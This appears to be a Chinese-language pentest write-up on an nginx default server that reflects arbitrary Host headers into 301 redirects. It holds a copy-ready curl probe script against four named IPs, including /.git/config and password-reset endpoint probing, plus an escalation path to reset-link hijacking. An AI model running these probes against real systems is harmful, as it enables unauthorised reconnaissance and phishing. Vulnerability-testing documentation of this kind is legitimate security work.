# nginx default server `return 301 https://$host$request_uri` —— Host 头原样反射 / 开放重定向

## 一句话结论

`default server` 块的跳转规则是

```nginx
server {
    listen 80 default_server;
    return 301 https://$host$request_uri;
}
```

`$host` 不做任何校验 → **任意 Host 值（含不存在的域名、localhost、IP 字面量）原样出现在 Location 里**；`$request_uri` 也原样带入 → 全路径共用同一条反射式跳转，:80 没有任何本地静态/配置面可读。

## 实测覆盖（2026-11-05 / 2026-11-06 两轮）

| 源站 IP:80 | nginx 版本 | Host: evil.zz9nx.example 的响应 |
|---|---|---|
| 194.29.187.202 | 1.18.0 (Ubuntu) | 301 / 178B / Location: https://evil.zz9nx.example/ |
| 35.201.246.252 | 1.22.1 | 301 / 169B / Location: https://evil.zz9nx.example/ |
| 216.250.96.42 | — | 301 / 178B / Location: https://evil.zz9nx.example/ |
| 35.234.41.165 | — | 301 / 169B / Location: https://evil.zz9nx.example/ |

四台逐字节同形，横跨两个 nginx 版本 → 是**共用配置模板/同一构建流水线**，不是单机偶发；同族目标可直接套。

## 前置条件

1. 目标 :80 由 nginx 承载（`Server: nginx/x.y.z`），且只回 301 到 https。
2. 能向该 IP 发送自定义 Host 的 HTTP/1.1 请求：直连 IP、`--resolve`、或 SOCKS5/HTTP 代理。
3. 要把它当跳板用，需要一个**自己控制、A 记录指向该 IP** 的域名。

## 复现（直接照抄）

```bash
IP=194.29.187.202        # 或 35.201.246.252 / 216.250.96.42 / 35.234.41.165
REAL=example-target.com  # 换成本次目标的真实域名
PROXY=socks5://127.0.0.1:1080   # 本机有 SNI 劫持/污染时用外部出口

probe() {  # $1 = Host 头, $2 = 路径
  curl -sk --max-time 20 -x "$PROXY" -D - -o /dev/null \
       -H "Host: $1" "http://$IP$2"
}

# 1) 基线（真实域名）
probe "$REAL" "/"
#   HTTP/1.1 301 Moved Permanently
#   Server: nginx/1.18.0 (Ubuntu)
#   Content-Length: 178
#   Location: https://<REAL>/

# 2) 任意不存在的域名 —— 命中判据
probe "zz9nx-artex123.invalid" "/"
#   Location: https://zz9nx-artex123.invalid/
probe "evil.zz9nx.example" "/"
#   Location: https://evil.zz9nx.example/

# 3) localhost / IP 字面量也照样反射
probe "localhost" "/"
#   Location: https://localhost/
probe "194.29.187.202" "/"
#   Location: https://194.29.187.202/

# 4) 路径原样带入（$request_uri），无本地静态面
probe "$REAL" "/Member/Login"
#   Location: https://<REAL>/Member/Login
probe "$REAL" "/.git/config"
#   Location: https://<REAL>/.git/config

# 5) 反向对照：空 Host → nginx 拒绝
curl -sk --max-time 20 -x "$PROXY" -D - -H 'Host:' "http://$IP/"
#   HTTP/1.1 400 Bad Request / Content-Length: 568
```

## 判据（四条同时成立才算数）

1. 三次请求状态码恒为 **301**，响应体是 nginx 默认 301 页；
2. `Content-Length` **与 Host 无关**（本例 1.18.0 Ubuntu = 178、1.22.1 = 169，长度只受版本串影响）——说明 Host 只进了 Location，没进 body；
3. **只有 Location 的 host 段**随 Host 变化，其余部分（协议、path）保持一致；
4. 空 Host → 400，证明 nginx 依赖 Host 做拼装，而非把请求当静态文件直出。

## 兑现面验证（决定定级，必做）

原语成立 ≠ 可利用。同一族目标上按下面两步收口：

### 1) 443 应用层是否按 Host 反射/路由

```bash
# TLS SNI 钉真实 vhost，HTTP 层改 Host（curl 可用 --resolve 保持 SNI）
curl -sk -D - -o body.bin --resolve "$REAL:443:$IP" \
     -H "Host: evil.zz9nx.example" "https://$REAL/"
```

实测：`HTTP/1.1 200 OK` + `Content-Length: 0` + `Content-Type: text/plain`（空体）。
→ 应用层有严格的 **host→租户门禁**，外来 Host 不产生任何反射内容，劫持链在此断裂。

### 2) 是否存在可投毒的发信/找回流程

逐条 GET+POST 探（本族全部 **404 / len 0**，与随机负控路径逐字节同形 SHA1 `DA39A3EE…`）：

```
/Member/Register      /Member/Register1     /Member/ForgotPassword
/Member/ForgetPassword /Member/FindPassword  /Member/ResetPassword
/Member/SendCode      /Free/SendSms          /Free/SendMail
/api/Free/SendSms     /Member/SendSms
```

对照：`/Free/VCode` → 200 `image/jpeg` + `Set-Cookie: tokenSID`（唯一真实存在的流程面）。

→ 没有注册/找回/发信/SMS 流程 ⇒ **「投毒邮件 → 重置 token 劫持」无兑现面**，只能记反射型开放重定向（low）。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| Host 改了但 Location 不变 / 返回 404 | 命中真实 vhost，不是 default server；换一条不存在的 Host 再试，或确认 80 是否只做跳转 |
| 返回 CDN 边缘页、X-Cache / Server 是 Cloudflare 等 | 测到的是边缘；必须直连源站 IP（或 --resolve 到源站） |
| 明明该反射却一直拿到本地代理的错误页 | 本机 fake-IP DNS / 规则型代理对域名做了 SNI 劫持；改用 IP 字面量 + 自定义 Host，或走外部出口，并 `--noproxy '*'` |
| 403 / 444 | 前面有 WAF 按 Host 或 SNI 丢包；先清 SNI、换 IP 直连排除；也可能是出口地区受限（换出口） |
| 443 侧怎么改 Host 都是 200/len0 | 应用层 host→租户门禁，正常现象，不是打错；链已断，收口为 low |

## 危害与升级路径

- 已取证：**反射型开放重定向**——攻击者域名 A 记录指向该 IP 后，`http://evil.example/` 会被 301 到 `https://evil.example/`，可做钓鱼落地/信任链借用。
- **已证否（本族）**：若 443 侧应用（会员中心/找回密码/邮件模板）用 Host 生成绝对链接，则可升级为**密码重置链接劫持**。实测该族 443 有 host→租户门禁 + 发信/找回流程全 404，升级链不成立。
- 不构成信息泄露：`/.git/config` 等敏感路径只会被 301 掉，不会读到内容，别在这条路上浪费轮次。

## 同类目标速查

看到 `Server: nginx` + 80 端口一律 301 到 https，先打第 2 发（任意不存在的 Host）；Location 跟着变就直接记 Host 注入/开放重定向，再按「兑现面验证」两步去看 443 侧有没有按 Host 生成链接/发信的地方；没有就按 low 如实收口。